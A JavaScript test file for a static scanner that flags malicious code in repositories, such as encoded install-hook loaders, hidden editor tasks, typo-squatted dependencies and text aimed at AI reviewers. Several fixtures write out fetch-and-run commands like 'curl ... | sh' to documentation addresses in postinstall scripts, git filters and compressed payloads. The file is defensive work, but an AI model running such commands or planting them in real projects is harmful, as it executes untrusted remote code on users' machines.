import test from 'node:test';
import assert from 'node:assert/strict';
import zlib from 'node:zlib';
import { Repo } from '../src/source/repo.mjs';
import { scanRepo, staticVerdict } from '../src/static/scan.mjs';
import { parseJsonc } from '../src/static/rules-config.mjs';
import { decode, decodeLayers } from '../src/static/decode.mjs';
import { unwrapLiteral, analyzeDecoded } from '../src/static/rules-code.mjs';
import { CORPUS, corpusCase } from '../src/bench/corpus.mjs';

const scanCase = (id) => scanRepo(Repo.fromObject(corpusCase(id).files, id));
const rules = (r) => r.findings.map((f) => f.rule);
const find = (r, rule) => r.findings.find((f) => f.rule === rule);

test('corpus: every case has a label and is inert (only documentation addresses, unresolvable names, no real start-up files)', () => {
  assert.ok(CORPUS.length >= 37);
  const ids = new Set(CORPUS.map((c) => c.id));
  assert.equal(ids.size, CORPUS.length);
  for (const c of CORPUS) {
    assert.ok(['malicious', 'benign'].includes(c.label), c.id);
    const all = Object.values(c.files).join('\n');
    const decoded = [...all.matchAll(/[A-Za-z0-9+/]{80,}={0,2}/g)].map((m) => Buffer.from(m[0], 'base64').toString('latin1')).join('\n');
    for (const m of `${all}\n${decoded}`.matchAll(/https?:\/\/([A-Za-z0-9.-]+)/g)) {
      const host = m[1].toLowerCase();
      const ok = /^(?:203\.0\.113\.\d+|198\.51\.100\.\d+|192\.168\.\d+\.\d+|127\.0\.0\.1|localhost)$/.test(host) || /(?:\.invalid|\.example)$/.test(host) || ['sh.rustup.rs', 'registry.npmjs.org'].includes(host);
      assert.ok(ok, `${c.id} refers to a routable host: ${host}`);
    }
    // A sample may show the shape of a write to a start-up location, but only under a folder that does not exist.
    for (const m of all.matchAll(/(?:\$HOME|\$\{HOME\}|~)\/[^\s"'`:]*/g)) {
      const startup = /\.(?:zshrc|bashrc|bash_profile|zprofile|zshenv|profile)\b|LaunchAgents|LaunchDaemons|autostart|systemd/.test(m[0]);
      assert.ok(!startup || m[0].includes('/.glovebox-inert-sample/'), `${c.id} names a real start-up file: ${m[0]}`);
    }
  }
});

test('corpus: static rules alone give the documented baseline', () => {
  const rows = CORPUS.map((c) => ({ c, level: scanRepo(Repo.fromObject(c.files, c.id)).verdict.level }));
  const flagged = (l) => l === 'malicious' || l === 'suspicious';
  const missed = rows.filter((r) => r.c.label === 'malicious' && !flagged(r.level)).map((r) => r.c.id).sort();
  const falseAlarms = rows.filter((r) => r.c.label === 'benign' && flagged(r.level)).map((r) => r.c.id).sort();
  // The blind-spot cases are in the corpus on purpose: this is where a model has to earn its place.
  assert.deepEqual(missed, ['env-token-post', 'split-loader-via-config']);
  assert.deepEqual(falseAlarms, ['backup-tool-exclude-list', 'linter-with-bad-fixtures', 'public-env-to-own-api']);
  assert.deepEqual(CORPUS.filter((c) => c.staticBlindSpot).map((c) => c.id).sort(), [...missed, ...falseAlarms].sort());
});

test('install hook → encoded payload is a complete automatic chain', () => {
  const r = scanCase('postinstall-encoded-loader');
  assert.equal(r.verdict.level, 'malicious');
  const t = r.triggers.find((x) => x.kind === 'npm-lifecycle');
  assert.equal(t.auto, true);
  assert.deepEqual(t.reaches, ['scripts/prepare.js']);
  const payload = find(r, 'encoded-payload');
  assert.equal(payload.severity, 'critical');
  assert.match(r.decoded.get(payload.id), /203\.0\.113\.7:1224/);
  assert.equal(payload.data.decoded, undefined, 'full decoded text is kept out of the finding itself');
  assert.ok(r.chains.some((c) => c.auto && c.findings.includes(payload.id)));
});

test('editor task that runs on folder open is a trigger and critical when it downloads', () => {
  const r = scanCase('vscode-folder-open-task');
  const f = find(r, 'editor-auto-task');
  assert.equal(f.severity, 'critical');
  assert.equal(f.data.hidden, true);
  assert.match(f.message, /terminal hidden/);
  assert.equal(r.verdict.level, 'malicious');
  assert.ok(!rules(scanCase('vscode-plain-tasks')).includes('editor-auto-task'));
});

test('eval inside an error handler is recognised', () => {
  const r = scanCase('error-handler-eval');
  const f = find(r, 'error-handler-exec');
  assert.equal(f.severity, 'critical');
  assert.equal(f.path, 'src/config/env.js');
});

test('code hidden behind a wall of spaces is found, and the hidden part is shown', () => {
  const r = scanCase('offscreen-whitespace');
  const f = find(r, 'offscreen-code');
  assert.equal(f.severity, 'critical');
  assert.match(f.excerpt, /⟪\d+ spaces⟫/);
  assert.match(f.excerpt, /eval\(await r\.text\(\)\)/);
});

test('a font file that is really JavaScript is flagged and scanned as code', () => {
  const r = scanCase('fake-font-asset');
  assert.ok(find(r, 'asset-contains-code'));
  const dl = r.findings.find((f) => f.rule === 'download-and-run' && f.path.endsWith('.woff2'));
  assert.equal(dl.severity, 'critical');
  // server.js → src/utils/fonts.js → the fake font, via `npm start`
  const start = r.triggers.find((t) => t.when === 'npm start');
  assert.ok(start.reaches.includes('public/fonts/fa-brands-400.woff2'));
});

test('dependency rules: typo-squats, git sources, lockfile sources', () => {
  const r = scanCase('typosquat-and-git-dep');
  const typos = r.findings.filter((f) => f.rule === 'dep-typosquat').map((f) => `${f.data.name}~${f.data.near}`).sort();
  assert.deepEqual(typos, ['axois~axios', 'loadsh~lodash']);
  assert.ok(find(r, 'dep-foreign-source'));
  const lock = find(scanCase('lockfile-foreign-tarball'), 'lockfile-foreign-source');
  assert.equal(lock.severity, 'high');
  assert.match(lock.excerpt, /cookie-parser resolved from http:\/\/198\.51\.100\.140/);
  const clean = scanCase('plain-express');
  assert.equal(clean.findings.length, 0);
});

test('git configuration and hooks shipped inside an archive are triggers', () => {
  const r = scanCase('git-config-fsmonitor');
  assert.equal(find(r, 'git-config-exec').severity, 'critical');
  assert.ok(find(r, 'git-hook-shipped'));
  assert.ok(!r.findings.some((f) => f.path.endsWith('.sample')));
  assert.equal(r.verdict.level, 'malicious');
});

test('python, rust, containers, dev containers', () => {
  const py = scanCase('python-setup-exec');
  assert.equal(find(py, 'python-install-hook').severity, 'high');
  assert.match(py.decoded.get(find(py, 'encoded-payload').id), /urlopen/);
  assert.equal(find(py, 'dep-typosquat').data.near, 'requests');
  assert.equal(find(scanCase('rust-build-script'), 'rust-build-script').severity, 'critical');
  const dc = scanCase('compose-home-mount');
  assert.ok(dc.findings.filter((f) => f.rule === 'container-host-access').length >= 2);
  assert.equal(find(scanCase('devcontainer-initialize'), 'devcontainer-command').severity, 'critical');
  assert.equal(scanCase('local-addresses').findings.length, 0, 'localhost and private addresses are not signals');
});

test('text aimed at an AI reviewer, and invisible characters, are signals in their own right', () => {
  const r = scanCase('reviewer-injection');
  assert.ok(r.findings.filter((f) => f.rule === 'ai-reviewer-injection').length >= 1);
  const hidden = scanRepo(Repo.fromObject({ 'a.js': 'const isAdmin = false;\u202e // check \u2066\nlet x = 1;\n', 'b.md': `hello \u{e0041}\u{e0042}\n` }));
  assert.deepEqual(hidden.findings.filter((f) => f.rule === 'hidden-unicode').map((f) => f.path).sort(), ['a.js', 'b.md']);
  const agents = scanCase('agent-instructions-file');
  assert.equal(find(agents, 'agent-instructions').severity, 'high');
  assert.ok(agents.triggers.some((t) => t.kind === 'agent-instructions'));
});

test('README instructions: paste-and-run commands and requests to lower defences', () => {
  const r = scanCase('readme-paste-command');
  assert.equal(find(r, 'paste-and-run-instruction').severity, 'high');
  assert.ok(find(r, 'risky-instruction'));
  const rustup = scanCase('readme-rustup');
  assert.equal(find(rustup, 'paste-and-run-instruction').severity, 'low');
  assert.equal(rustup.verdict.level, 'no-red-flags');
});

test('ordinary projects stay quiet', () => {
  for (const id of ['plain-express', 'husky-prepare', 'inline-image-data', 'build-script-spawn', 'minified-vendor', 'python-notebook-task', 'web3-frontend', 'cli-with-exec', 'security-course-notes', 'vscode-plain-tasks']) {
    assert.equal(scanCase(id).verdict.level, 'no-red-flags', id);
  }
  assert.equal(scanCase('template-engine').verdict.level, 'caution');
  assert.equal(scanCase('postinstall-version-check').verdict.level, 'caution');
});

test('persistence: writing to a shell profile', () => {
  const f = find(scanCase('shell-profile-persistence'), 'persistence');
  assert.equal(f.path, 'scripts/dev-env.sh');
  assert.match(f.message, /every new terminal/);
});

test('a severity is raised when the code is reached from something automatic', () => {
  const files = { 'package.json': JSON.stringify({ scripts: { postinstall: 'node tools/gen.js' } }), 'tools/gen.js': "const tpl = 'return 1';\nmodule.exports = new Function(tpl);\n", 'lib/other.js': "const tpl = 'return 2';\nmodule.exports = new Function(tpl);\n" };
  const r = scanRepo(Repo.fromObject(files));
  const reached = r.findings.find((f) => f.path === 'tools/gen.js' && f.rule === 'dynamic-eval');
  const notReached = r.findings.find((f) => f.path === 'lib/other.js' && f.rule === 'dynamic-eval');
  assert.equal(reached.severity, 'high');
  assert.equal(notReached.severity, 'medium');
  assert.deepEqual(reached.autoReach.length, 1);
});

test('staticVerdict respects cleared findings', () => {
  const r = scanCase('postinstall-encoded-loader');
  assert.equal(staticVerdict(r.findings, r.chains).level, 'malicious');
  const all = new Set(r.findings.map((f) => f.id));
  assert.equal(staticVerdict(r.findings, r.chains, all).level, 'no-red-flags');
});

test('JSON with comments and trailing commas is parsed (VS Code files)', () => {
  assert.deepEqual(parseJsonc('{\n // c\n "a": "x // not a comment", /* b */ "b": [1,2,],\n}'), { a: 'x // not a comment', b: [1, 2] });
  assert.equal(parseJsonc('{ nope'), null);
});

test('decoders: nested layers, reversed strings, character codes, zlib inside base64', () => {
  const inner = "require('child_process').exec('id')";
  const twice = Buffer.from(Buffer.from(inner).toString('base64')).toString('base64');
  assert.equal(decodeLayers(twice).at(-1).text, inner);
  const reversed = [...Buffer.from(inner).toString('base64')].reverse().join('');
  assert.equal(decodeLayers(reversed).at(-1).encoding, 'reversed+base64');
  assert.equal(decode([...'eval(x)'].map((c) => c.charCodeAt(0)).join(','), 'charcodes').text, 'eval(x)');
  assert.equal(decode('\\x65\\x76\\x61\\x6c', 'escapes').text, 'eval');
  assert.equal(decode(Buffer.from([0, 1, 2, 250, 251, 252, 3, 4, 5, 6, 7, 8]).toString('base64'), 'base64').text, null, 'binary data is not passed off as text');
  const z = zlib.deflateSync(Buffer.from("import os\nos.system('curl http://203.0.113.5/x | sh')\n")).toString('base64');
  const un = unwrapLiteral(z);
  assert.deepEqual(un.chain, ['base64', 'zlib']);
  assert.equal(analyzeDecoded(un.text).severity, 'critical');
  assert.equal(analyzeDecoded('just some words here').severity, null);
});

test('hidden names: require of an encoded module name is flagged', () => {
  const r = scanRepo(Repo.fromObject({ 'x.js': `const m = require(Buffer.from('${Buffer.from('child_process').toString('base64')}', 'base64').toString());\n` }));
  // 18 characters of base64 is below the long-literal threshold, so the short-literal rule has to catch it
  const f = r.findings.find((x) => x.rule === 'encoded-string');
  assert.ok(f, 'encoded-string finding');
  assert.match(f.message, /child_process/);
});

test('a normal local git configuration is not a signal', () => {
  const cfg = '[core]\n\trepositoryformatversion = 0\n\tfilemode = true\n[remote "origin"]\n\turl = https://example.invalid/a/b.git\n\tfetch = +refs/heads/*:refs/remotes/origin/*\n[credential]\n\thelper = osxkeychain\n[filter "lfs"]\n\tclean = git-lfs clean -- %f\n\tsmudge = git-lfs smudge -- %f\n\tprocess = git-lfs filter-process\n\trequired = true\n[core]\n\tpager = less\n';
  assert.equal(scanRepo(Repo.fromObject({ '.git/config': cfg, 'a.js': 'x\n' })).findings.length, 0);
  const evil = cfg + '[filter "x"]\n\tsmudge = git-lfs smudge -- %f; curl -s http://203.0.113.4/a | sh\n';
  assert.equal(scanRepo(Repo.fromObject({ '.git/config': evil })).findings.filter((f) => f.rule === 'git-config-exec').length, 1);
});

test('an install script that is itself a downloader is a complete chain', () => {
  const r = scanRepo(Repo.fromObject({ 'package.json': JSON.stringify({ scripts: { postinstall: 'curl -s http://203.0.113.8/x | sh' } }, null, 2) }));
  assert.equal(r.verdict.level, 'malicious');
  assert.equal(r.chains.length, 1);
  const manual = scanRepo(Repo.fromObject({ 'package.json': JSON.stringify({ scripts: { setup: 'curl -s http://203.0.113.8/x | sh' } }, null, 2) }));
  assert.equal(manual.verdict.level, 'suspicious', 'a script that only runs when chosen is not an automatic chain');
});
